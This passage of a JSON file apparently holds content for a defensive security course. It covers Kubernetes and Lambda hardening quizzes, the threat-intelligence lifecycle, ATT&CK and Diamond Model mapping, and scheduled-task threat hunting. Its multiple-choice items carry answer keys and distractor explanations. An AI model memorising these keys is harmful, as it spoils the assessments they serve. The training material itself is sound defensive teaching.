            "3": "AMI publishers build images; deploying, updating and running them is customer lifecycle work; no publisher pushes updates into a running cluster uninvited."
          }
        },
        {
          "q": "Pod spec: image payments:latest, securityContext null, service account with get/list secrets in prod. Highest-impact fix pair?",
          "o": [
            "Pin the image to a digest only",
            "Add runAsNonRoot/readOnlyRootFilesystem/dropped caps and scope the service account RBAC; both shrink compromise impact",
            "Enable pod autoscaling and add a HPA",
            "Move workloads to a managed node group"
          ],
          "a": 1,
          "why": "Hardening context limits in-container capability; scoped RBAC caps post-compromise cluster access. Image pinning helps supply chain but not blast radius.",
          "d": {
            "0": "Digest pinning hardens the supply chain but changes nothing about what a compromised container can do; the question asks for the highest-impact pair against compromise impact, which is context plus RBAC.",
            "2": "Autoscaling and an HPA address availability under load; neither shrinks what a compromised pod can reach; wrong control class entirely.",
            "3": "A managed node group changes who updates nodes; it does not touch this pod's security context or the service account's cluster reach; the blast radius is unchanged."
          }
        },
        {
          "q": "A Lambda config contains a literal DB password and a wildcard IAM role. Order of remediation?",
          "o": [
            "Encrypt the environment variables first",
            "Move the secret to a secrets manager with scoped access, then replace the wildcard role with least-privilege statements",
            "Add a WAF in front of the function URL",
            "Rotate the password monthly and document the rotation"
          ],
          "a": 1,
          "why": "Structural fixes first: secret location and role scope determine what any single compromise yields; rotation cadence treats symptoms.",
          "d": {
            "0": "Encrypting the environment variables hardens storage at rest; but the role that reads configuration still receives decrypted values; the structural problem (secret location and role scope) survives the encryption.",
            "2": "A WAF protects the function's HTTP front door; the exposure here is the function's own identity and configuration, which no WAF touches.",
            "3": "Monthly rotation with documentation manages the symptom on a schedule; the secret remains in plaintext config and the role remains a wildcard between rotations; structural fixes come first."
          }
        },
        {
          "q": "A serverless function passes S3 event object keys into a shell command. Which control most directly fixes it?",
          "o": [
            "Scope the execution role more tightly",
            "Remove shell invocation; use library APIs on validated keys; shell plus untrusted event data is command injection",
            "Enable S3 server-side encryption with KMS",
            "Increase the function's timeout setting"
          ],
          "a": 1,
          "why": "The injection lives at the shell boundary; eliminating the shell or strictly validating and quoting the key removes the flaw class itself.",
          "d": {
            "0": "Scoping the execution role limits what the injection achieves afterward; it does not fix the injection itself; the flaw lives at the shell boundary, not in the policy.",
            "2": "Server-side encryption protects stored objects; the untrusted key is already inside the function's runtime when it reaches the shell; storage encryption is upstream of the flaw.",
            "3": "Timeout tuning governs how long the function may run; an injected command executes immediately at function speed; the control is unrelated to the flaw."
          }
        }
      ]
    },
    {
      "id": "threatintel",
      "title": "Threat Intelligence & Hunting",
      "code": "CTI",
      "skill": "Run the CTI lifecycle, map adversary behavior to ATT&CK and Diamond pivots, and execute hypothesis-driven hunts that end in detections.",
      "blurb": "CTI lifecycle and levels, IoCs and frameworks, hypothesis-driven hunting, STIX/TAXII sharing.",
      "tags": "att&ck kill chain diamond model stix taxii ioc ttp hunting lifecycle enrichment",
      "subs": [
        {
          "id": "cti",
          "title": "CTI lifecycle & levels",
          "mins": 10,
          "puzzle": {
            "q": "Your CTI team ships a weekly report. Week 1: 40 pages. Week 2: 44. Week 6 the SOC lead replies-all: stop sending these; we have never used one. The team's quality scores are perfect and the writing is excellent. Which lifecycle stage is broken, and why does excellent writing make it worse?",
            "hint": "Direction comes first for a reason; who was asked which question before the first page was written?",
            "answer": "The broken stage is direction: nobody asked the consumers which decisions the product should serve, so the team optimized for volume and polish; which makes it worse because a 44-page unread report looks like success in every metric except the only one that matters (was it used). Feedback would have caught it: the lifecycle is a loop, and a loop with a dead feedback stage produces increasingly refined answers to questions nobody asked."
          },
          "analogy": {
            "model": "CTI without direction is a personal shopper with no client brief: they buy beautifully; designer labels, perfect fit; while you stand in the kitchen wondering why nothing matches your actual week.",
            "breaks": "A personal shopper sees your wardrobe; an intel team sees only external threats, so it cannot self-correct against your real priorities; you must state the decisions you face. And unlike clothes, stale intelligence is not merely unused, it is harmful: analysts spend triage minutes on indicators from campaigns that ended before the report shipped."
          },
          "practice": {
            "worked": "Rebuilding the product from direction, narrating each interview: ask each consumer for their decision, not their data wants. The SOC lead decides which detections to build this quarter; that is tactical (TTPs, detection-ready). The CFO decides whether the budget ask is justified; strategic (sector trends, loss data). The IR lead decides who is likely hitting us and how they operate; operational (campaign profiles). One team, three products, three cadences. The artifact's table is the deliverable matrix; the direction interviews are how you filled it in.",
            "step2": "Nearly finished: the tactical consumer (detection engineering) answers: we need detections for the ISO-lure campaign in our sector. One judgment remains: convert that into the intelligence requirement statement; the one sentence the collection plan must serve.",
            "step2sol": "Requirement: identify the delivery, execution and persistence techniques of ISO-lure campaigns targeting our sector, with behavioral detail sufficient to build detections (parent-child process chains, file paths, task names); not hashes, which die with the campaign. A good requirement names the decision (build detections), the adversary behavior needed, and the form (behavioral, detection-ready).",
            "step3": "Half done: you must now run the feedback stage for the first time in the team's history. Design it: what do you ask, whom, how often, and what artifact proves the loop closed?",
            "step3sol": "Ask consumers quarterly: which product items did you act on, which decisions did they serve, what question went unanswered? Ask after every major product: was it used, and what would have made it more usable? The closing artifact: a one-page feedback log mapping each shipped item to acted-on or not; the same discipline as the hunting lesson's documentation rule: unrecorded feedback is feedback that never happened.",
            "blank": "Blank slate: your CTI team of two must serve a 200-person security organization. Draft the direction document: the five stakeholder interviews you run, the requirement statement template, and the three products you will actually produce; with cadence and format for each."
          },
          "critique": {
            "brief": "A CTI manager's quarterly review contains one metric that quietly rewards the wrong behavior.",
            "code": "Q3 CTI KPIs:\n- Reports published: 12 (up from 9)\n- Indicators delivered: 4,800 (up 30%)\n- Analyst certifications: 2 new\n- Consumer feedback score: not collected this quarter",
            "fix": "Publishing volume and indicator counts measure production, not intelligence; the feedback line shows the team is flying blind on the only KPI that measures value: intelligence acted upon. Correct: lead with consumer outcome metrics; decisions informed, detections built, hunts launched; and treat report counts as capacity, not performance. The broken assumption: more output means more value; without feedback, that correlation is unmeasured and often negative."
          },
          "intro": "<p><strong>Cyber Threat Intelligence (CTI)</strong> turns raw security data into decisions that help teams defend better. Good intel follows a 6-step lifecycle driven by clear requirements and serves three audiences: <strong>Strategic</strong> (executives), <strong>Operational</strong> (IR/SOC leads), and <strong>Tactical</strong> (analysts and detection engineers).</p>",
          "artifact": {
            "caption": "CTI products vs audiences",
            "type": "table",
            "body": "Level        Question answered                 Audience\n<span class=\"kw\">Strategic</span>    Enter this market? Raise budget?  execs, board\nOperational  Which campaigns target us, and    SOC leads, IR\n             how do the crews operate?         managers\n<span class=\"err\">Tactical</span>     Which TTPs and IoCs to detect     detection engineers,\n             and block this quarter?           SOC analysts\n<span class=\"cm\"># same intel team, three deliverables, three deadlines, three formats</span>",
            "notes": "<p><span class=\"an\">Read</span>Level defines format, not quality. A board paper full of IP addresses and a SOC feed full of market analysis are both wrong products; the failure mode is audience mismatch, not missing data.</p>"
          },
          "explain": "<div class=\"explain\"><h4>The 6-step CTI lifecycle</h4><ol><li><strong>Direction</strong>: ask stakeholders what decisions they actually need to make (Priority Intelligence Requirements).</li><li><strong>Collection</strong>: gather raw internal telemetry and external feeds.</li><li><strong>Processing</strong>: clean, normalize, and deduplicate the data.</li><li><strong>Analysis</strong>: turn processed data into actionable findings with confidence levels.</li><li><strong>Dissemination</strong>: deliver the right format to the right team (short brief for leadership, detection rules for SOC).</li><li><strong>Feedback</strong>: ask consumers what helped and what was noise so the next cycle improves.</li></ol><h4>The three levels of CTI</h4><ul><li><strong>Strategic</strong>: big-picture trends, industry risk, and budget decisions (for executives).</li><li><strong>Operational</strong>: active campaign motives, targets, and upcoming attacks (for SOC/IR managers).</li><li><strong>Tactical</strong>: concrete TTPs, IoCs, and detection signatures (for analysts and engineers).</li></ul><h4>Common traps</h4><ul><li>Shipping a 44-page weekly PDF nobody reads means you skipped Direction and Feedback.</li></ul></div>",
          "simple": {
            "title": "Question to product",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">direction</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">analysis</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">decision ready</text></svg>"
          },
          "recall": "CTI lifecycle: Direction, Collection, Processing, Analysis, Dissemination, Feedback. Match the level (Strategic, Operational, Tactical) to the consumer's decisions.",
          "quiz": [
            {
              "q": "The CFO asks whether ransomware justifies a 40% budget increase. Which intel level answers?",
              "o": [
                "Tactical; block the current ransomware hashes first",
                "Strategic; sector trends, targeting and loss data distilled for an investment decision",
                "Operational; profile the active ransomware crews in detail",
                "Technical; run a phishing simulation and report click rates"
              ],
              "a": 1,
              "why": "Investment decisions are strategic questions; the answer must weigh likelihood and impact, not indicator lists.",
              "d": {
                "0": "Blocking current hashes is tactical triage; it does not answer an investment question; the CFO needs likelihood and impact reasoning, which indicator lists cannot supply.",
                "2": "Crew profiles are operational intelligence; useful to IR, but a budget decision needs sector trend and loss modeling; profiling the adversary answers a different question.",
                "3": "Click-rate simulations measure one human control; a 40 percent budget decision needs the full loss picture; a single metric cannot carry an investment case."
              }
            },
            {
              "q": "Your SOC feed ships indicators that are 14 months old and mostly domains. Most likely lifecycle failure?",
              "o": [
                "Analysis; the analysts were underqualified",
                "Feedback/dissemination loop; without consumer feedback the team kept producing stale indicators nobody uses",
                "Collection; adding more sources would fix it",
                "Direction; the stakeholders changed mid-cycle"
              ],
              "a": 1,
              "why": "Aging, unused indicators signal the loop is open at the feedback stage; more collection would compound, not fix, the problem.",
              "d": {
                "0": "Analyst skill was not the failure mode; even excellent analysts produce waste without direction; and the artifacts were polished, so quality was never the gap.",
                "2": "More sources into a dead feedback loop multiplies the waste; collection volume was never the problem; the product was disconnected from consumption.",
                "3": "Stakeholder drift is possible, but the symptom pattern (14 months of age, nobody uses it) points at the ongoing loop stage, not a one-time handoff."
              }
            },
            {
              "q": "A retail chain receives: 'FIN7-style point-of-sale malware campaign targets hospitality, uses memory scraping and gift-card fraud for monetization.' Which level is this?",
              "o": [
                "Strategic; it names a threat group",
                "Operational; it profiles an adversary's campaign and methods against a sector",
                "Tactical; it lacks IP addresses and hashes",
                "It is not intelligence, it is news"
              ],
              "a": 1,
              "why": "Campaign-level actor behavior mapped to a victim sector is operational intelligence; tactical would add detection-ready TTPs and indicators.",
              "d": {
                "0": "Naming a group does not make intelligence strategic; a named actor's campaign behavior against a sector is operational; strategic would add what it means for investment and policy decisions.",
                "2": "The description includes behavior and monetization; it lacks only detection-ready indicators to be tactical; the level matches its content, which is operational.",
                "3": "It is exactly intelligence; actor behavior, targeting rationale and method, processed for a consumer's defensive decision; news is the unprocessed version of this."
              }
            },
            {
              "q": "The strategic assessment must answer: can ransomware put us out of business? Drawing on the l2 threats module's ransomware lifecycle, which analytical choice makes the assessment defensible rather than merely scary?",
              "o": [
                "Cite the largest ransomware payment in recent news as the cost estimate",
                "Model the l2 lifecycle stages against our own controls; initial access, staging, encryption, exfiltration; and score realistic detection and recovery per stage; the defensible number comes from our architecture's demonstrated weaknesses, not from headline payments",
                "Assume full encryption within 24 hours as the worst case",
                "Average the ransom demands reported across our industry"
              ],
              "a": 1,
              "why": "Strategic assessments earn credibility by tracing the generic threat through the organization's actual control gaps; the l2 lifecycle supplies the structure, and per-stage control scoring supplies the number.",
              "d": {
                "0": "Headline payments are single data points from other architectures; defensible strategy needs your own control gaps, not the most dramatic anecdote available.",
                "2": "A 24-hour assumption is a scenario input, not an assessment; without stage-by-stage control scoring it is an unfalsifiable scare number; the lifecycle gives you the structure to justify whatever number you pick.",
                "3": "Industry averages average other companies' gaps; useful as a sanity check, useless as your number; the l2 lifecycle lets you derive your own, which is the whole analytical value."
              }
            }
          ]
        },
        {
          "id": "frameworks",
          "title": "IoCs, ATT&CK, kill chain & Diamond",
          "mins": 13,
          "puzzle": {
            "q": "Your blocking list contains 3,000 IoCs from the last two years. The current campaign's C2 rotates domains daily; your team blocks each new domain within hours; and the implant still lands, moves and persists. A junior asks: are we winning? We block everything they use. Check the scoreboard with the pyramid of pain: what is the daily domain block actually costing the adversary, and what would hurt?",
            "hint": "On the pyramid, how much does it cost an adversary to register a new domain; versus to change how their loader executes?",
            "answer": "The daily blocks cost the adversary nearly nothing; domain rotation sits at the cheapest layer of the pyramid, often automated before your block lands. That is why nothing changes: you are fighting at the layer they rent. What hurts is higher up; detecting the PowerShell download pattern, the scheduled-task persistence shape, the process chains; because changing tradecraft requires engineering work and retesting against every victim. Blocking is rent; detection is renovation."
          },
          "analogy": {
            "model": "The pyramid of pain is a landlord's ladder of tenant costs: changing the parking spot (IoCs) is free, changing the apartment (infrastructure patterns) is annoying, renovating the plumbing (tools) is expensive, and moving cities (behavior and TTPs) upends their whole life.",
            "breaks": "Landlords raise costs deliberately and tenants pay once; adversaries choose their layer strategically; a low-cost actor lives at the bottom, a capable one treats the top as home turf. And the model compresses time: TTP changes do happen (tool swaps, new loaders), so even behavioral detections need coverage review, not set-and-forget."
          },
          "practice": {
            "worked": "Mapping the artifact event by event, reasoning per mapping: spearphishing attachment (T1566.001); delivery stage, detected by mail telemetry. PowerShell download (T1059.001); execution, detected by script-block logging. Scheduled task (T1053.005); persistence, detected by process and task logs. SMB admin-share movement (T1021.002); lateral movement, detected by network and authentication logs. Then the Diamond row: adversary Crew31, capability loader v3, infrastructure the VPS, victim finance. The pivot comment (same ASN in March) shows the discipline: infrastructure is the corner you can query at machine scale.",
            "step2": "Nearly finished: you pivot on the ASN and find two more hosts serving loader v3. One judgment remains: state exactly what the pivot proved and; critically; what it did not, in one sentence each.",
            "step2sol": "Proved: the same infrastructure class hosted Crew31 payloads in two time windows, linking the campaigns at the infrastructure layer with high confidence for that layer. Did not prove: the same adversary; infrastructure is rented and shared; only behavioral overlap (identical loader code, same TTP sequence) elevates the link from shared-hosting coincidence to attribution.",
            "step3": "Half done: your organization can detect and block each artifact stage. Finish the coverage analysis: build the three-column table (stage, detect, block) for all four events, then answer the question the table exists for.",
            "step3sol": "Delivery: detect (mail gateway), block (attachment policy). Execution: detect (script block), block partially (application control). Persistence: detect (task creation), block (task ACLs, partially). Lateral movement: detect (authentication anomalies), block (SMB restrictions). The question: where is detect-yes-block-no? Those stages are early-warning-only gaps; a real defense needs a block or a rapid response at each stage, and the table converts the unanswerable 'are we covered?' into four checkable rows.",
            "blank": "Blank slate: take your organization's last real incident (or a supplied scenario) and produce the full framework pass: ATT&CK technique mapping with evidence per technique, kill-chain stage assignment, Diamond Model quadrants with one pivot each, and the coverage table; format specified so a peer can replicate it."
          },
          "critique": {
            "brief": "A SOC manager's dashboard makes one substitution that quietly flatters the coverage number.",
            "code": "ATT&CK COVERAGE DASHBOARD\n- Techniques with at least one detection rule: 87/142 = 61%\n- Trend: +6 points this quarter\n- Note: rules counted include 41 rules\n  disabled for noise, 12 with no data source\n  connected, and 1 test rule.",
            "fix": "Counting rules as coverage inflates the denominator with dead weight; 41 disabled, 12 dataless and 1 test rule detect nothing; coverage is techniques with functioning, enabled, data-fed detections. Correct: count only active rules whose data source is verified, and track the disabled-rule list as its own metric with review dates. The broken assumption: a written rule is a working detection; the operational state, not the authorship, is what defends."
          },
          "intro": "<p>Blocking individual IPs and hashes (IoCs) is fragile because attackers swap them in minutes. Frameworks like the <strong>Cyber Kill Chain</strong>, <strong>MITRE ATT&amp;CK</strong>, and the <strong>Diamond Model</strong> help you track attacker <em>behaviors</em> (TTPs), which are much harder for adversaries to change.</p>",
          "artifact": {
            "caption": "incident events mapped to ATT&CK + Diamond Model",
            "type": "table",
            "body": "Observed event                          ATT&CK technique\nSpearphishing attachment opened         T1566.001\n<span class=\"err\">PowerShell downloads payload            T1059.001</span>\n<span class=\"err\">Scheduled task for persistence          T1053.005</span>\nSMB admin-share lateral movement        T1021.002\nDiamond: Adversary=Crew31   Capability=loader v3\n          Infrastructure=185.x.x.x VPS   Victim=finance dept\n<span class=\"cm\"># pivot on infrastructure: same ASN hosted Crew31 C2 in March</span>",
            "notes": "<p><span class=\"an\">Read</span>Each observed event maps to a technique ID, which anchors detections regardless of the crew's infrastructure rotation. The Diamond row is the hunting instruction: infrastructure pivots first, because it is queryable in passive DNS and your own telemetry.</p>"
          },
          "diagram": {
            "title": "Diamond Model pivot structure",
            "svg": "<svg viewBox=\"0 0 720 220\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"290\" y=\"20\" width=\"140\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"45\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">ADVERSARY</text><rect x=\"60\" y=\"90\" width=\"160\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"115\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">CAPABILITY</text><rect x=\"500\" y=\"90\" width=\"160\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"115\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">INFRASTRUCTURE</text><rect x=\"290\" y=\"160\" width=\"140\" height=\"40\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"185\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"12\">VICTIM</text><line x1=\"220\" y1=\"110\" x2=\"500\" y2=\"110\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"320\" y1=\"60\" x2=\"180\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"400\" y1=\"60\" x2=\"540\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"200\" y1=\"130\" x2=\"310\" y2=\"165\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"520\" y1=\"130\" x2=\"410\" y2=\"165\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"115\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">pivot on any vertex</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>Three core threat frameworks</h4><ul><li><strong>Pyramid of Pain</strong>: hashes, IPs, and domains sit at the bottom (easy for attackers to change). Tools and <strong>TTPs</strong> (Tactics, Techniques, and Procedures) sit at the top (painful for attackers to rebuild).</li><li><strong>Cyber Kill Chain</strong>: 7 linear stages from Reconnaissance to Actions on Objectives. Breaking an early stage (like Delivery or Exploitation) prevents all downstream stages.</li><li><strong>MITRE ATT&amp;CK</strong>: a comprehensive matrix of real-world adversary tactics (the 'why', like Persistence) and techniques (the 'how', like Scheduled Tasks <code>T1053</code>). Great for mapping detection coverage.</li><li><strong>Diamond Model</strong>: links four corners of an intrusion: <strong>Adversary</strong>, <strong>Infrastructure</strong>, <strong>Capability</strong>, and <strong>Victim</strong>.</li></ul><h4>Common traps</h4><ul><li>A 2-year-old list of 3,000 IPs mostly creates false positives; invest detection engineering into ATT&amp;CK behaviors instead.</li></ul></div>",
          "simple": {
            "title": "Behavior outlives IPs",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">IoCs rotate</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">kill chain</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ATT&CK TTPs</text></svg>"
          },
          "recall": "IoCs (IPs/hashes) expire fast; ATT&CK TTPs last. Kill Chain breaks early stages; ATT&CK maps detections; Diamond links Adversary, Infrastructure, Capability, and Victim.",
          "quiz": [
            {
              "q": "In the artifact, which Diamond pivot follows most naturally from the last line?",
              "o": [
                "Victim; interview the finance department staff about the phishing mail",
                "Infrastructure; hunt telemetry and passive DNS for other hosts on the same ASN serving similar payloads",
                "Capability; request the loader's source code from the malware vendor",
                "Adversary; profile the crew's funding and motivation"
              ],
              "a": 1,
              "why": "The artifact's own comment does the pivot: infrastructure is the corner you can query at scale, and shared ASN hosting reveals related C2 and staging.",
              "d": {
                "0": "Interviewing victims gathers narrative color; but the pivot the artifact sets up is machine-scale: telemetry and passive DNS on shared ASN hosts; interviews scale linearly, queries scale exponentially.",
                "2": "The malware vendor does not hold the loader's source; and requesting it confuses capability analysis (reversing your own sample) with Diamond pivoting (finding related infrastructure).",
                "3": "Funding and motivation profiling is long-cycle strategic work; valuable eventually, but it pivots on nothing you can query; the Diamond's power is pivoting from the observable corner first."
              }
            },
            {
              "q": "Why does blocking IoCs alone fail against a capable adversary?",
              "o": [
                "IoCs cannot be automated into firewall rules",
                "Infrastructure rotates cheaply; techniques persist across campaigns, so detection must anchor on behavior (TTPs), not on addresses",
                "IoCs are only valid for ransomware incidents",
                "ATT&CK has fully replaced IoC workflows"
              ],
              "a": 1,
              "why": "Any actor can rent new VPS addresses in minutes; the PowerShell-into-persistence pattern costs far more to change than the IP it calls.",
              "d": {
                "0": "IoCs automate into firewall rules perfectly; that is their entire operational appeal and exactly why over-reliance on them is the trap; automation is not the failure, brittleness is.",
                "2": "IoCs apply to every threat class; domains, hashes and IPs from commodity malware to advanced actors; scope was never the issue, rotation speed is.",
                "3": "ATT&CK complements rather than replaces IoC workflows; feeds still matter for triage and retro-hunting; the lesson is about anchoring, not abolition."
              }
            },
            {
              "q": "The kill chain's value over a flat alert list is what, exactly?",
              "o": [
                "It ranks alerts by severity for the SOC queue",
                "It models stages; showing where an early block (delivery, exploitation) prevents all later stages, and where your detection gaps sit",
                "It replaces the need for an incident timeline",
                "It maps directly to CVSS scoring for vulnerabilities"
              ],
              "a": 1,
              "why": "Stage modeling converts individual alerts into coverage analysis: which stages you detect, which you block, which you miss entirely.",
              "d": {
                "0": "Severity ranking is queue management; the kill chain's contribution is stage modeling, which answers coverage questions a sorted alert list structurally cannot.",
                "2": "The kill chain does not replace the timeline; it organizes findings into stages the timeline then populates; the two artifacts answer different questions.",
                "3": "CVSS scores vulnerabilities, not intrusion progress; the kill chain models adversary stages; the frameworks overlap nowhere."
              }
            },
            {
              "q": "Your SIEM's phishing rule (l2 security operations) fires on any email containing a URL with a newly registered domain. Reusing that detection with the pyramid of pain, why is it a good long-term anchor compared with blocking yesterday's phishing URLs?",
              "o": [
                "Newly registered domains are always malicious, so the rule is precise",
                "The rule detects a behavior pattern (domain age as a delivery characteristic) that survives infrastructure rotation; anchor detections on adversary-agnostic signals that cost the attacker something to evade, unlike URL blocklists, which the campaign rotates past",
                "SIEM rules cannot process URL lists efficiently",
                "Domain registration data is free, so the rule is cheap to run"
              ],
              "a": 1,
              "why": "Characteristic-based detections (fresh domains, lookalike patterns) sit higher on the pyramid than specific IoCs; they survive rotation and generalize to the next campaign.",
              "d": {
                "0": "Newly registered domains are a strong prior, not a certainty; the rule's value is behavioral generality; treating the signal as deterministic creates the false-positive problem that kills rules, which is why tuning from l2 pairs with it.",
                "2": "SIEMs process URL lists routinely; efficiency was never the constraint; the real limitation of URL lists is that they describe yesterday's campaign.",
                "3": "Cost to you is irrelevant to detection longevity; a free signal that rotates past is worthless; the question asked what survives the adversary's cheapest move."
              }
            }
          ]
        },
        {
          "id": "hunting",
          "title": "Hypothesis-driven threat hunting",
          "mins": 13,
          "puzzle": {
            "q": "Your hunt hypothesis 'attackers create scheduled tasks on servers' ran across 412 servers and matched 3,188 events. A teammate declares the hunt failed: three thousand hits, obviously all noise. Read the artifact's breakdown; what did the teammate skip, and what would have made the number meaningful on day one?",
            "hint": "3,188 is not one number. What two populations is it actually composed of?",
            "answer": "The teammate skipped the baseline step: the artifact splits 3,188 into the SCCM software-push baseline (expected, explainable) and 6 outliers with the wrong parent (w3wp.exe), wrong host role (database servers) and off-hours timing. The hunt did not fail; it succeeded at the only step that matters: separating normal from abnormal, which is what the baseline was for. A hypothesis without a baseline definition produces numbers; with one, it produces findings."
          },
          "analogy": {
            "model": "Threat hunting is birdwatching with a hypothesis: you do not walk into the forest asking whether there are birds; you go looking for the one woodpecker that drums at 3 a.m., and you can only recognize it because you first learned what every other dawn chorus sounds like.",
            "breaks": "Birds do not change their calls because you are listening; adversaries observe defenses and adapt; your baseline is a snapshot of behavior the next campaign may deliberately mimic. And forests hold stable species counts, while server fleets churn: software pushes, new deployments and staff changes shift the baseline monthly, so it needs refreshing, not venerating."
          },
          "practice": {
            "worked": "Designing the hunt, committing to each element in writing: hypothesis; attackers abuse scheduled-task creation on servers for persistence. Data; 30 days of EDR process events, servers only (long enough for baselines, scoped enough to query). Baseline definition; task creation by SCCM, admin tooling and change-management windows is expected; anything else is candidate signal. Query; schtasks creation where the parent is outside the baseline set. Outcome branches; anomalies become incidents; confirmed-clean hunts become standing detections. The discipline is writing the baseline BEFORE querying, so the anomaly definition cannot be fitted to whatever comes back.",
            "step2": "Nearly finished: your query returns the 6 database-server matches with w3wp.exe as parent. One judgment remains: before escalating, what must you verify about those 6 events to rule out the most common benign explanation for a web server worker spawning task creation?",
            "step2sol": "Verify whether a legitimate application or scheduled-job framework on those hosts spawns schtasks from the web worker; check change tickets and deployment tooling process trees; application pools doing scheduled work is a known pattern, and the discriminating test is whether the created task names and actions map to a known application behavior.",
            "step3": "Half done: the 6 matches are unexplained after ticket checks; likely real. Finish the hunt: specify the escalation package contents and the standing-detection rule you would write either way.",
            "step3sol": "Package: the exact query, the time window, the 6 events with full process trees, the baseline definition, and the verification steps already taken; enough for IR to start without re-deriving your work. Standing detection: alert on task creation where the parent is a web or application server worker on database-tagged hosts, outside change windows; converting the hypothesis into permanent coverage, which is the hunt's real deliverable.",
            "blank": "Blank slate: fresh intel says your sector is targeted via search-engine-poisoned installers. Write the complete hunt plan: hypothesis in one sentence, data sources and duration, baseline definition, the query logic, and both outcome branches with their concrete deliverables."
          },
          "critique": {
            "brief": "A hunter's summary of a clean two-week hunt. One sentence quietly destroys the institutional value.",
            "code": "HUNT COMPLETE: SMB admin-share lateral\nmovement, 14 days, 60 endpoints.\nResult: nothing found.\nHypothesis retired. No further action.\nQueries archived in personal notes.",
            "fix": "Two losses: 'no further action' discards the coverage gained; a documented negative result is exactly the evidence that this technique is covered, or that telemetry is blind, which the summary should distinguish; and personal-notes archiving means the next hunter rebuilds everything. Correct: convert the hypothesis and queries into a standing detection or a documented coverage statement in the shared hunt register, stating explicitly whether the null result reflects absence of activity or absence of telemetry. The broken assumption: a null result is a null value."
          },
          "intro": "<p><strong>Threat hunting</strong> is proactive: instead of waiting for an alert to fire, you start with a specific <strong>hypothesis</strong> ('attackers are using scheduled tasks for persistence'), build a <strong>baseline</strong> of normal activity, investigate outliers, and turn every successful hunt into an automated detection rule.</p>",
          "artifact": {
            "caption": "hunt: T1053.005 schtasks abuse across 412 servers",
            "type": "terminal",
            "body": "Hypothesis: attackers create scheduled tasks on servers for persistence\nData: 30 days of EDR process events, 412 servers\nQuery: schtasks /create where parent != sccm or admin tooling\n<span class=\"kw\">Matches: 3,188 (SCCM software pushes; expected baseline)</span>\n<span class=\"err\">Matches: 6 on db-prod-02..04, parent = w3wp.exe, off-hours</span>\n<span class=\"cm\"># web-server process spawning task creation on DB servers: follow up</span>",
            "notes": "<p><span class=\"an\">Read</span>The 3,188 baseline is what makes the 6 anomalies meaningful; without the expected pattern, six matches prove nothing. Hunt output: confirm the incident, or tune the query into a standing detection. Both are deliverables.</p>"
          },
          "diagram": {
            "title": "Hunt loop",
